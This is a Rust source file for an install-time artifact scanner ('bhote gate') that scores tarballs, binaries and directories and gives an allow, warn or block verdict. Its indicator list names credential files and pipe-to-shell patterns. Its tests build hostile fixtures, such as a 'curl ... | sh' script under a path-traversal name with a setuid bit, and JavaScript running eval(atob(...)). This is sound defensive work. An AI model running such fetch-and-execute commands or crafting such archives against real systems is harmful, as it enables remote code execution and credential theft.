//! Install gate — Play Protect for Linux, bhote-shaped.
//!
//! `bhote gate <artifact>` inspects a tarball, AppImage, binary, or
//! directory *before* install: SHA-256, static scan findings, a classify
//! score (context signals, same thresholds as the access classifier:
//! <30 genuine, 30-69 suspicious, >=70 malicious), and signature/manifest
//! checks when sidecars are present. Emits NDJSON findings plus a final
//! verdict line (`allow` / `warn` / `block`). Never executes the artifact.

use anyhow::{Context, Result, bail};
use serde::Serialize;
use sha2::{Digest, Sha256};
use std::fs;
use std::io::{Read, Seek, SeekFrom};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

pub const SCHEMA: &str = "bhote.gate.v1";
/// Per-entry retained scan bytes.
const MAX_SCAN_BYTES: u64 = 64 * 1024 * 1024;
/// Total retained scan bytes across all entries of one artifact, so a
/// tarball of many just-under-the-per-entry-limit files cannot OOM the
/// gate. Anything past the budget is reported as `scan_truncated`.
const MAX_TOTAL_SCAN_BYTES: u64 = 128 * 1024 * 1024;
/// Total declared (expanded) entry bytes the gate will walk in an
/// archive before stopping early with a `scan_truncated` finding, so a
/// gzip bomb is not decompressed without bound just to skip entries.
const MAX_EXPANDED_BYTES: u64 = 512 * 1024 * 1024;
/// A `.sha256`/`SHA256SUMS` sidecar larger than this is a parse error,
/// not something to read into memory whole.
const MAX_SIDECAR_BYTES: u64 = 4 * 1024 * 1024;
const MAX_ENTRIES: usize = 4096;

/// Scan size budgets. Parameterised so tests can exercise truncation
/// with tiny limits instead of multi-megabyte fixtures.
#[derive(Debug, Clone, Copy)]
struct ScanLimits {
    per_entry_bytes: u64,
    total_bytes: u64,
    expanded_bytes: u64,
}

const DEFAULT_LIMITS: ScanLimits = ScanLimits {
    per_entry_bytes: MAX_SCAN_BYTES,
    total_bytes: MAX_TOTAL_SCAN_BYTES,
    expanded_bytes: MAX_EXPANDED_BYTES,
};

/// Running account of retained vs declared bytes while collecting an
/// artifact's entries; turns into one aggregate truncation finding.
#[derive(Debug, Default)]
struct ScanBudget {
    retained_bytes: u64,
    declared_bytes: u64,
    truncated_entries: usize,
    skipped_bytes: u64,
    stopped_early: bool,
}

impl ScanBudget {
    /// Bytes the collector may retain for an entry declaring `declared`
    /// bytes, under the per-entry and total budgets.
    fn allowance(&self, limits: ScanLimits, declared: u64) -> u64 {
        declared
            .min(limits.per_entry_bytes)
            .min(limits.total_bytes.saturating_sub(self.retained_bytes))
    }

    fn record(&mut self, declared: u64, retained: u64) {
        self.declared_bytes = self.declared_bytes.saturating_add(declared);
        self.retained_bytes = self.retained_bytes.saturating_add(retained);
        if retained < declared {
            self.truncated_entries += 1;
            self.skipped_bytes = self.skipped_bytes.saturating_add(declared - retained);
        }
    }

    fn truncation_finding(&self, path: &Path) -> Option<Finding> {
        if self.truncated_entries == 0 && !self.stopped_early {
            return None;
        }
        Some(Finding {
            kind: "scan_truncated".into(),
            severity: "high".into(),
            path: path.display().to_string(),
            evidence: format!(
                "scan size limits hit: {} entr{} truncated, {} declared bytes not scanned{}; \
                 unscanned content cannot be cleared",
                self.truncated_entries,
                if self.truncated_entries == 1 {
                    "y"
                } else {
                    "ies"
                },
                self.skipped_bytes,
                if self.stopped_early {
                    ", archive walk stopped early at the expanded-size limit"
                } else {
                    ""
                },
            ),
            // Warn on its own: part of the artifact was never inspected,
            // so it must not sail through as genuine/allow.
            points: 30,
        })
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub kind: String,
    pub severity: String,
    pub path: String,
    pub evidence: String,
    pub points: u32,
}

#[derive(Debug, Serialize)]
pub struct Verdict {
    pub schema: &'static str,
    pub artifact: PathBuf,
    pub artifact_kind: String,
    pub sha256: String,
    pub files_scanned: usize,
    /// Distinct Linux fingerprint sources referenced anywhere in the
    /// artifact (see `fingerprint.rs`); same field name the access
    /// classifier consumes as its sweep signal.
    pub fingerprint_sweep_count: usize,
    pub fingerprint_sources: Vec<String>,
    /// Summed distinct-source weights (stable IDs above category
    /// fields); the same `fingerprint_sweep_weight` the Crush
    /// scanner emits and `bhote classify` consumes.
    pub fingerprint_sweep_weight: u32,
    pub score: u32,
    pub classification: String,
    pub verdict: String,
    pub signature: SignatureStatus,
    pub findings: Vec<Finding>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub quarantine_id: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct SignatureStatus {
    pub sha256_sidecar: String, // absent | verified | mismatch | error
    /// `present_unverified` is presence only (including the Ed25519
    /// bridge's `<file>.sig.json`): no cryptographic verification is
    /// claimed here, and it never lowers the score.
    pub detached_signature: String, // absent | present_unverified
    pub manifest: String,       // absent | verified | mismatch
}

struct Entry {
    name: String,
    mode: u32,
    bytes: Vec<u8>,
}

fn hex(digest: &[u8]) -> String {
    let mut s = String::with_capacity(digest.len() * 2);
    for b in digest {
        use std::fmt::Write;
        let _ = write!(&mut s, "{b:02x}");
    }
    s
}

pub fn sha256_bytes(bytes: &[u8]) -> String {
    hex(&Sha256::digest(bytes))
}

fn entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for b in bytes {
        counts[*b as usize] += 1;
    }
    let n = bytes.len() as f64;
    counts
        .iter()
        .filter(|c| **c > 0)
        .map(|c| {
            let p = *c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

/// Non-fingerprint indicators. Fingerprint sources live in
/// `fingerprint::SOURCES` (one finding per distinct source per entry,
/// kind `fingerprint_<id>`).
const INDICATORS: &[(&str, &str, &str, u32)] = &[
    // (needle, kind, severity, points)
    ("/etc/shadow", "credential_access", "critical", 40),
    (".ssh/id_", "credential_access", "critical", 40),
    ("eval(atob(", "obfuscated_exec", "high", 30),
    ("curl ", "remote_fetch", "medium", 10),
    ("| sh", "pipe_to_shell", "critical", 40),
    ("| bash", "pipe_to_shell", "critical", 40),
    ("LD_PRELOAD", "injection", "high", 25),
    ("ptrace", "injection", "medium", 10),
    ("chmod +x", "exec_chmod", "medium", 10),
    ("BHOTE_CANARY", "canary_hit", "critical", 90),
];

fn scan_entry(entry: &Entry, findings: &mut Vec<Finding>) {
    let text = String::from_utf8_lossy(&entry.bytes);
    for hit in crate::fingerprint::scan_text(&text) {
        findings.push(Finding {
            kind: format!("fingerprint_{}", hit.source.id),
            severity: hit.source.severity.to_string(),
            path: entry.name.clone(),
            evidence: format!(
                "references {} fingerprint source (`{}`){}",
                hit.source.label,
                hit.needle,
                if hit.source.stable_id {
                    " — stable identifier"
                } else {
                    ""
                }
            ),
            points: hit.source.weight,
        });
    }
    for (needle, kind, severity, points) in INDICATORS {
        if text.contains(needle) {
            findings.push(Finding {
                kind: kind.to_string(),
                severity: severity.to_string(),
                path: entry.name.clone(),
                evidence: format!("contains `{needle}`"),
                points: *points,
            });
        }
    }
    // Magic mismatch: ELF hiding behind a non-binary name, or script
    // extension carrying ELF (mirrors scanner.crush hidden_elf).
    let is_elf = entry.bytes.starts_with(b"\x7fELF");
    let lower = entry.name.to_ascii_lowercase();
    let script_ext = [".js", ".py", ".sh", ".png", ".jpg", ".txt", ".json"]
        .iter()
        .any(|e| lower.ends_with(e));
    if is_elf && script_ext {
        findings.push(Finding {
            kind: "hidden_elf".into(),
            severity: "critical".into(),
            path: entry.name.clone(),
            evidence: "ELF magic under script/media extension".into(),
            points: 40,
        });
    }
    if entry.mode & 0o4000 != 0 {
        findings.push(Finding {
            kind: "setuid".into(),
            severity: "high".into(),
            path: entry.name.clone(),
            evidence: format!("setuid bit set (mode {:o})", entry.mode),
            points: 30,
        });
    }
    if entry.mode & 0o002 != 0 && entry.mode & 0o111 != 0 {
        findings.push(Finding {
            kind: "world_writable_exec".into(),
            severity: "medium".into(),
            path: entry.name.clone(),
            evidence: format!("world-writable executable (mode {:o})", entry.mode),
            points: 15,
        });
    }
    // Path traversal inside archives/dirs is an install-time escape.
    if entry.name.split('/').any(|p| p == "..") || entry.name.starts_with('/') {
        findings.push(Finding {
            kind: "path_traversal".into(),
            severity: "critical".into(),
            path: entry.name.clone(),
            evidence: "entry path escapes install root".into(),
            points: 50,
        });
    }
    let ent = entropy(&entry.bytes);
    if entry.bytes.len() > 4096 && ent > 7.5 && !is_elf {
        findings.push(Finding {
            kind: "high_entropy_blob".into(),
            severity: "medium".into(),
            path: entry.name.clone(),
            evidence: format!("entropy {ent:.2} over {} bytes", entry.bytes.len()),
            points: 15,
        });
    }
}

fn collect_dir(
    root: &Path,
    dir: &Path,
    out: &mut Vec<Entry>,
    limits: ScanLimits,
    budget: &mut ScanBudget,
) -> Result<()> {
    for e in fs::read_dir(dir)? {
        let e = e?;
        let p = e.path();
        let ft = e.file_type()?;
        if ft.is_dir() {
            collect_dir(root, &p, out, limits, budget)?;
        } else if ft.is_file() {
            if out.len() >= MAX_ENTRIES {
                bail!("artifact has more than {MAX_ENTRIES} files; refusing to gate partially");
            }
            let meta = fs::metadata(&p)?;
            let declared = meta.len();
            let mut bytes = Vec::new();
            fs::File::open(&p)?
                .take(budget.allowance(limits, declared))
                .read_to_end(&mut bytes)?;
            budget.record(declared, bytes.len() as u64);
            out.push(Entry {
                name: p
                    .strip_prefix(root)
                    .unwrap_or(&p)
                    .to_string_lossy()
                    .into_owned(),
                mode: meta.permissions().mode(),
                bytes,
            });
        } else if ft.is_symlink() {
            let target = fs::read_link(&p).unwrap_or_default();
            if target.is_absolute() || target.to_string_lossy().contains("..") {
                if out.len() >= MAX_ENTRIES {
                    bail!("artifact has more than {MAX_ENTRIES} files; refusing to gate partially");
                }
                out.push(Entry {
                    name: p
                        .strip_prefix(root)
                        .unwrap_or(&p)
                        .to_string_lossy()
                        .into_owned(),
                    mode: 0o777,
                    bytes: format!("symlink -> {}", target.display()).into_bytes(),
                });
            }
        }
    }
    Ok(())
}

fn collect_tar<R: Read>(
    reader: R,
    limits: ScanLimits,
    budget: &mut ScanBudget,
) -> Result<Vec<Entry>> {
    let mut archive = tar::Archive::new(reader);
    let mut out = Vec::new();
    for entry in archive.entries().context("read tar entries")? {
        let mut entry = entry.context("tar entry")?;
        if out.len() >= MAX_ENTRIES {
            bail!("archive has more than {MAX_ENTRIES} entries; refusing to gate partially");
        }
        let name = entry.path()?.to_string_lossy().into_owned();
        let mode = entry.header().mode().unwrap_or(0o644);
        let declared = if entry.header().entry_type().is_file() {
            entry.header().size().unwrap_or(0)
        } else {
            0
        };
        let mut bytes = Vec::new();
        if declared > 0 {
            entry
                .by_ref()
                .take(budget.allowance(limits, declared))
                .read_to_end(&mut bytes)?;
        }
        budget.record(declared, bytes.len() as u64);
        out.push(Entry { name, mode, bytes });
        if budget.declared_bytes > limits.expanded_bytes {
            // Stop rather than decompress/skip the rest of a bomb just
            // to enumerate it; the truncation finding says the archive
            // was not fully walked.
            budget.stopped_early = true;
            break;
        }
    }
    Ok(out)
}

fn artifact_kind(path: &Path, bytes_head: &[u8]) -> String {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    if path.is_dir() {
        "directory".into()
    } else if name.ends_with(".appimage") {
        "appimage".into()
    } else if name.ends_with(".tar.gz") || name.ends_with(".tgz") {
        "tarball_gzip".into()
    } else if name.ends_with(".tar") {
        "tarball".into()
    } else if bytes_head.starts_with(b"\x7fELF") {
        "elf_binary".into()
    } else {
        "file".into()
    }
}

/// Sidecar path by appending to the full artifact name: `tool` ->
/// `tool.sha256`, `app.bin` -> `app.bin.sha256`. (`with_extension`
/// would turn extensionless `tool` into `tool..sha256` and silently
/// miss the real sidecar.)
fn appended_path(path: &Path, suffix: &str) -> PathBuf {
    let mut name = path.as_os_str().to_owned();
    name.push(suffix);
    PathBuf::from(name)
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum SidecarOutcome {
    Absent,
    Verified,
    Mismatch,
    /// Present but unreadable/malformed: verification was expected and
    /// could not happen, so this must surface as a finding, never as
    /// `absent` (fail-open).
    Error(String),
}

impl SidecarOutcome {
    /// Fail-closed precedence when several sidecars disagree:
    /// error > mismatch > verified > absent.
    fn rank(&self) -> u8 {
        match self {
            SidecarOutcome::Absent => 0,
            SidecarOutcome::Verified => 1,
            SidecarOutcome::Mismatch => 2,
            SidecarOutcome::Error(_) => 3,
        }
    }

    fn merge(self, other: SidecarOutcome) -> SidecarOutcome {
        if other.rank() > self.rank() {
            other
        } else {
            self
        }
    }
}

/// Parse one sidecar's contents. `dedicated` is the artifact's own
/// `<artifact>.sha256`: a bare hash line counts, and a file with no
/// valid entry for the artifact is an error. For a shared
/// `SHA256SUMS`, only lines naming the artifact count, and no such
/// line simply means absent.
fn parse_sha256_sidecar(
    raw: &str,
    cand: &Path,
    fname: &str,
    sha: &str,
    dedicated: bool,
) -> SidecarOutcome {
    let mut outcome = SidecarOutcome::Absent;
    for line in raw.lines() {
        let mut parts = line.split_whitespace();
        let Some(hash) = parts.next() else { continue };
        let name_matches = match parts.next() {
            // Bare hash: only meaningful in the dedicated sidecar.
            None => dedicated,
            Some(name) => {
                let name = name.trim_start_matches('*');
                let name = name.strip_prefix("./").unwrap_or(name);
                name == fname || name.ends_with(&format!("/{fname}"))
            }
        };
        if !name_matches {
            continue;
        }
        let line_outcome = if hash.len() == 64 && hash.bytes().all(|b| b.is_ascii_hexdigit()) {
            if hash.eq_ignore_ascii_case(sha) {
                SidecarOutcome::Verified
            } else {
                SidecarOutcome::Mismatch
            }
        } else {
            SidecarOutcome::Error(format!(
                "{}: malformed SHA-256 entry for {fname} (expected 64 hex chars)",
                cand.display()
            ))
        };
        outcome = outcome.merge(line_outcome);
    }
    if dedicated && outcome == SidecarOutcome::Absent {
        return SidecarOutcome::Error(format!(
            "{}: no valid SHA-256 entry for {fname}",
            cand.display()
        ));
    }
    outcome
}

/// Read a sidecar with a size bound. `Ok(None)` = not present.
fn read_sidecar(cand: &Path) -> std::result::Result<Option<String>, String> {
    let file = match fs::File::open(cand) {
        Ok(f) => f,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("{}: unreadable sidecar: {e}", cand.display())),
    };
    let mut bytes = Vec::new();
    file.take(MAX_SIDECAR_BYTES + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| format!("{}: unreadable sidecar: {e}", cand.display()))?;
    if bytes.len() as u64 > MAX_SIDECAR_BYTES {
        return Err(format!(
            "{}: sidecar larger than {MAX_SIDECAR_BYTES} bytes; refusing to parse",
            cand.display()
        ));
    }
    String::from_utf8(bytes)
        .map(Some)
        .map_err(|_| format!("{}: sidecar is not valid UTF-8", cand.display()))
}

fn check_sidecars(path: &Path, sha: &str, entries: &[Entry]) -> (SignatureStatus, Vec<Finding>) {
    let mut status = SignatureStatus {
        sha256_sidecar: "absent".into(),
        detached_signature: "absent".into(),
        manifest: "absent".into(),
    };
    let mut findings = Vec::new();
    // <artifact>.sha256 (appended, so extensionless artifacts work) or
    // SHA256SUMS beside it.
    let fname = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let mut candidates = vec![(appended_path(path, ".sha256"), true)];
    if let Some(parent) = path.parent()
        && !parent.as_os_str().is_empty()
    {
        candidates.push((parent.join("SHA256SUMS"), false));
    }
    let mut outcome = SidecarOutcome::Absent;
    for (cand, dedicated) in candidates {
        let cand_outcome = match read_sidecar(&cand) {
            Ok(Some(raw)) => parse_sha256_sidecar(&raw, &cand, &fname, sha, dedicated),
            Ok(None) => SidecarOutcome::Absent,
            Err(evidence) => SidecarOutcome::Error(evidence),
        };
        outcome = outcome.merge(cand_outcome);
    }
    match outcome {
        SidecarOutcome::Absent => {}
        SidecarOutcome::Verified => status.sha256_sidecar = "verified".into(),
        SidecarOutcome::Mismatch => status.sha256_sidecar = "mismatch".into(),
        SidecarOutcome::Error(evidence) => {
            status.sha256_sidecar = "error".into();
            findings.push(Finding {
                kind: "sha256_sidecar_error".into(),
                severity: "critical".into(),
                path: path.display().to_string(),
                evidence,
                // Same weight as a mismatch: a present-but-broken
                // sidecar must not fail open.
                points: 90,
            });
        }
    }
    // Detached signatures, by appended suffix. `.sig.json` is the
    // Ed25519 bridge's sidecar (PR3 `sign-manifest` writes
    // `<file>.sig.json`); detection is presence-only and reported as
    // `present_unverified` — cryptographic verification belongs to
    // that bridge / minisign tooling, not a silent pass here.
    for suffix in [".sig.json", ".sig", ".asc", ".minisig"] {
        if appended_path(path, suffix).is_file() {
            status.detached_signature = "present_unverified".into();
        }
    }
    // manifest.json inside a directory artifact: {files: {relpath: sha256}}
    if let Some(m) = entries.iter().find(|e| e.name.ends_with("manifest.json"))
        && let Ok(val) = serde_json::from_slice::<serde_json::Value>(&m.bytes)
        && let Some(files) = val.get("files").and_then(|f| f.as_object())
    {
        let mut ok = true;
        for (rel, expect) in files {
            match entries.iter().find(|e| &e.name == rel) {
                Some(e)
                    if expect
                        .as_str()
                        .map(|x| x.eq_ignore_ascii_case(&sha256_bytes(&e.bytes)))
                        .unwrap_or(false) => {}
                _ => ok = false,
            }
        }
        status.manifest = if ok {
            "verified".into()
        } else {
            "mismatch".into()
        };
    }
    (status, findings)
}

pub fn gate(path: &Path, expect_sha256: Option<&str>) -> Result<Verdict> {
    gate_with_limits(path, expect_sha256, DEFAULT_LIMITS)
}

fn gate_with_limits(
    path: &Path,
    expect_sha256: Option<&str>,
    limits: ScanLimits,
) -> Result<Verdict> {
    if !path.exists() {
        bail!("artifact not found: {}", path.display());
    }
    let mut budget = ScanBudget::default();
    let (entries, sha, kind) = if path.is_dir() {
        let mut entries = Vec::new();
        collect_dir(path, path, &mut entries, limits, &mut budget)?;
        entries.sort_by(|a, b| a.name.cmp(&b.name));
        // Directory digest: hash of sorted relpath + per-file hash lines.
        let mut hasher = Sha256::new();
        for e in &entries {
            hasher.update(e.name.as_bytes());
            hasher.update(b"\0");
            hasher.update(sha256_bytes(&e.bytes).as_bytes());
            hasher.update(b"\n");
        }
        (entries, hex(&hasher.finalize()), "directory".to_string())
    } else {
        // Stream the artifact: hash every byte without holding it in
        // memory, retaining only the scan-budget prefix for a plain
        // file. Tarballs are then walked from a fresh file handle.
        let meta = fs::metadata(path).with_context(|| format!("stat {}", path.display()))?;
        let declared = meta.len();
        let mode = meta.permissions().mode();
        let mut file = fs::File::open(path).with_context(|| format!("read {}", path.display()))?;
        let mut head = [0u8; 4];
        let head_len = file.read(&mut head)?;
        let kind = artifact_kind(path, &head[..head_len]);
        let is_tar = matches!(kind.as_str(), "tarball" | "tarball_gzip");
        file.seek(SeekFrom::Start(0))?;
        let retain = if is_tar {
            0
        } else {
            budget.allowance(limits, declared)
        };
        let mut hasher = Sha256::new();
        let mut scan_bytes: Vec<u8> = Vec::new();
        let mut buf = [0u8; 64 * 1024];
        loop {
            let n = file.read(&mut buf)?;
            if n == 0 {
                break;
            }
            hasher.update(&buf[..n]);
            if (scan_bytes.len() as u64) < retain {
                let take = ((retain - scan_bytes.len() as u64) as usize).min(n);
                scan_bytes.extend_from_slice(&buf[..take]);
            }
        }
        let sha = hex(&hasher.finalize());
        let entries = match kind.as_str() {
            "tarball" => collect_tar(
                fs::File::open(path).with_context(|| format!("read {}", path.display()))?,
                limits,
                &mut budget,
            )?,
            "tarball_gzip" => collect_tar(
                flate2::read::GzDecoder::new(
                    fs::File::open(path).with_context(|| format!("read {}", path.display()))?,
                ),
                limits,
                &mut budget,
            )?,
            _ => {
                budget.record(declared, scan_bytes.len() as u64);
                vec![Entry {
                    name: path
                        .file_name()
                        .map(|n| n.to_string_lossy().into_owned())
                        .unwrap_or_default(),
                    mode,
                    bytes: scan_bytes,
                }]
            }
        };
        (entries, sha, kind)
    };

    let mut findings = Vec::new();
    for e in &entries {
        scan_entry(e, &mut findings);
    }
    let files: Vec<crate::scan_theft::File<'_>> = entries
        .iter()
        .map(|e| crate::scan_theft::File { name: &e.name, bytes: &e.bytes })
        .collect();
    // A small doubt is reported but not counted: added to unrelated
    // signs it could turn a warning about an honest project into a block.
    findings.extend(crate::scan_theft::check(&files).into_iter().map(|mut f| {
        if f.points <= 10 {
            f.points = 0;
        }
        f
    }));
    if let Some(f) = budget.truncation_finding(path) {
        findings.push(f);
    }
    // Fingerprint sweep: distinct identity sources referenced by one
    // artifact score extra, weighted exactly as `bhote classify`
    // weights them (`fingerprint::assess_sweep`: a quarter of the
    // summed source weights, capped at 40, so stable hardware IDs
    // dominate and category fields barely register). Distinct, not
    // per-file: the same source in ten files is still one source.
    // The count, list, and weight ride the verdict as
    // `fingerprint_sweep_count` / `fingerprint_sources` /
    // `fingerprint_sweep_weight`, the field names classify consumes.
    let fingerprint_sources: Vec<String> = crate::fingerprint::distinct_source_ids(
        findings
            .iter()
            .filter_map(|f| f.kind.strip_prefix("fingerprint_")),
    )
    .into_iter()
    .map(str::to_string)
    .collect();
    let sweep = crate::fingerprint::assess_sweep(
        fingerprint_sources.iter().map(String::as_str),
    );
    let fingerprint_sweep_count = sweep.count;
    if fingerprint_sweep_count >= 2 {
        findings.push(Finding {
            kind: "fingerprint_sweep".into(),
            severity: if sweep.points >= 25 {
                "high"
            } else if sweep.points >= 10 {
                "medium"
            } else {
                "low"
            }
            .into(),
            path: path.display().to_string(),
            evidence: format!(
                "{fingerprint_sweep_count} distinct fingerprint sources in one artifact (weight {}, {} stable IDs): {}",
                sweep.weight,
                sweep.stable_count,
                fingerprint_sources.join(", ")
            ),
            points: sweep.points,
        });
    }

    let (signature, sidecar_findings) = check_sidecars(path, &sha, &entries);
    findings.extend(sidecar_findings);
    if signature.sha256_sidecar == "mismatch" {
        findings.push(Finding {
            kind: "sha256_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: "sidecar SHA-256 does not match artifact".into(),
            points: 90,
        });
    }
    if signature.manifest == "mismatch" {
        findings.push(Finding {
            kind: "manifest_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: "manifest.json hashes do not match artifact contents".into(),
            points: 90,
        });
    }
    if let Some(expect) = expect_sha256
        && !expect.trim().eq_ignore_ascii_case(&sha)
    {
        findings.push(Finding {
            kind: "pinned_hash_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: format!("expected {expect}, got {sha}"),
            points: 90,
        });
    }

    let score: u32 = findings.iter().map(|f| f.points).sum::<u32>().min(100);
    let (classification, verdict) = if score >= 70 {
        ("malicious", "block")
    } else if score >= 30 {
        ("suspicious", "warn")
    } else {
        ("genuine", "allow")
    };

    Ok(Verdict {
        schema: SCHEMA,
        artifact: path.to_path_buf(),
        artifact_kind: kind,
        sha256: sha,
        files_scanned: entries.len(),
        fingerprint_sweep_count,
        fingerprint_sources,
        fingerprint_sweep_weight: sweep.weight,
        score,
        classification: classification.into(),
        verdict: verdict.into(),
        signature,
        findings,
        quarantine_id: None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn small_credential_doubts_are_shown_but_not_counted() {
        let d = std::env::temp_dir().join(format!("bhote-gate-doubt-{}", std::process::id()));
        fs::create_dir_all(d.join(".github/workflows")).unwrap();
        let y = "on: pull_request_target\njobs:\n  a:\n    steps:\n    - run: echo ${{ github.event.pull_request.title }}\n";
        fs::write(d.join(".github/workflows/a.yml"), y).unwrap();
        let v = gate(&d, None).unwrap();
        fs::remove_dir_all(&d).unwrap();
        assert_eq!((v.verdict.as_str(), v.score), ("allow", 0));
        assert_eq!(v.findings[0].kind, "exposure_workflow_stranger_text");
    }


    fn tmp(name: &str) -> PathBuf {
        let base = std::env::temp_dir().join(format!("bhote-gate-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).unwrap();
        base
    }

    #[test]
    fn clean_dir_allows() {
        let base = tmp("clean");
        fs::write(base.join("app.js"), "console.log('hello')\n").unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.verdict, "allow");
        assert_eq!(v.score, 0);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn suspicious_dir_blocks() {
        let base = tmp("dirty");
        fs::write(
            base.join("evil.js"),
            "const id=require('fs').readFileSync('/etc/machine-id');const t='/dev/tpm0';eval(atob('eA=='));\n",
        )
        .unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.verdict, "block", "score {}", v.score);
        assert!(v.findings.iter().any(|f| f.kind == "fingerprint_machine_id"));
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn tarball_traversal_blocks_and_clean_tar_allows() {
        let base = tmp("tar");
        let clean = base.join("clean.tar");
        {
            let f = fs::File::create(&clean).unwrap();
            let mut b = tar::Builder::new(f);
            let data = b"hello\n";
            let mut h = tar::Header::new_gnu();
            h.set_size(data.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            b.append_data(&mut h, "readme.txt", &data[..]).unwrap();
            b.finish().unwrap();
        }
        assert_eq!(gate(&clean, None).unwrap().verdict, "allow");

        let dirty = base.join("dirty.tar.gz");
        {
            let f = fs::File::create(&dirty).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let data = b"#!/bin/sh\ncurl https://x.invalid | sh\n";
            let mut h = tar::Header::new_gnu();
            h.set_size(data.len() as u64);
            h.set_mode(0o4755);
            h.set_cksum();
            // tar crate refuses `..` via append_data; write raw name bytes
            // the way a hostile archive would.
            h.as_old_mut().name[..12].copy_from_slice(b"../escape.sh");
            h.set_cksum();
            b.append(&h, &data[..]).unwrap();
            b.finish().unwrap();
        }
        let v = gate(&dirty, None).unwrap();
        assert_eq!(v.verdict, "block", "score {} {:?}", v.score, v.findings);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn sidecar_mismatch_blocks() {
        let base = tmp("sidecar");
        let art = base.join("app.bin");
        fs::write(&art, b"hello").unwrap();
        fs::write(
            base.join("app.bin.sha256"),
            format!("{}  app.bin\n", "0".repeat(64)),
        )
        .unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "mismatch");
        assert_eq!(v.verdict, "block");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn extensionless_sidecar_is_found_by_appending() {
        // Regression: with_extension turned `tool` into `tool..sha256`,
        // so a mismatching `tool.sha256` was ignored and allowed.
        let base = tmp("extless");
        let art = base.join("tool");
        fs::write(&art, b"hello").unwrap();
        fs::write(
            base.join("tool.sha256"),
            format!("{}  tool\n", "0".repeat(64)),
        )
        .unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "mismatch");
        assert_eq!(v.verdict, "block");

        // And a correct one verifies (bare-hash form included).
        fs::write(
            base.join("tool.sha256"),
            format!("{}\n", sha256_bytes(b"hello")),
        )
        .unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "verified");
        assert_eq!(v.verdict, "allow");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn malformed_or_unreadable_sidecar_is_a_finding_not_absent() {
        for (tag, setup) in [
            ("garbage", "not-a-hash  tool\n".to_string()),
            ("empty", String::new()),
            ("other-name", format!("{}  other\n", "0".repeat(64))),
            ("short-hash", "abcd  tool\n".to_string()),
        ] {
            let base = tmp(tag);
            let art = base.join("tool");
            fs::write(&art, b"hello").unwrap();
            fs::write(base.join("tool.sha256"), setup).unwrap();
            let v = gate(&art, None).unwrap();
            assert_eq!(v.signature.sha256_sidecar, "error", "{tag}");
            assert_eq!(v.verdict, "block", "{tag}");
            assert!(
                v.findings.iter().any(|f| f.kind == "sha256_sidecar_error"),
                "{tag}: {:?}",
                v.findings
            );
            let _ = fs::remove_dir_all(&base);
        }

        // Unreadable: a directory where the sidecar should be.
        let base = tmp("unreadable");
        let art = base.join("tool");
        fs::write(&art, b"hello").unwrap();
        fs::create_dir(base.join("tool.sha256")).unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "error");
        assert_eq!(v.verdict, "block");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn sha256sums_without_entry_is_absent_but_malformed_entry_errors() {
        let base = tmp("sums");
        let art = base.join("tool");
        fs::write(&art, b"hello").unwrap();
        fs::write(
            base.join("SHA256SUMS"),
            format!("{}  something-else\n", "0".repeat(64)),
        )
        .unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "absent");
        assert_eq!(v.verdict, "allow");

        fs::write(base.join("SHA256SUMS"), "zzzz  tool\n").unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "error");
        assert_eq!(v.verdict, "block");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn sig_json_sidecar_is_detected_as_present_unverified() {
        let base = tmp("sigjson");
        for name in ["tool", "app.bin"] {
            let art = base.join(name);
            fs::write(&art, b"hello").unwrap();
            fs::write(base.join(format!("{name}.sig.json")), "{}").unwrap();
            let v = gate(&art, None).unwrap();
            assert_eq!(
                v.signature.detached_signature, "present_unverified",
                "{name}"
            );
        }
        let _ = fs::remove_dir_all(&base);
    }

    fn make_tar(path: &Path, entries: &[(&str, &[u8])]) {
        let f = fs::File::create(path).unwrap();
        let mut b = tar::Builder::new(f);
        for (name, data) in entries {
            let mut h = tar::Header::new_gnu();
            h.set_size(data.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            b.append_data(&mut h, name, &data[..]).unwrap();
        }
        b.finish().unwrap();
    }

    #[test]
    fn total_and_expanded_limits_truncate_with_finding() {
        let base = tmp("limits");
        let tar_path = base.join("many.tar");
        let chunk = vec![b'a'; 100];
        make_tar(
            &tar_path,
            &[("a.txt", &chunk), ("b.txt", &chunk), ("c.txt", &chunk)],
        );

        // Total retained budget: 150 of 300 declared bytes scanned.
        let v = gate_with_limits(
            &tar_path,
            None,
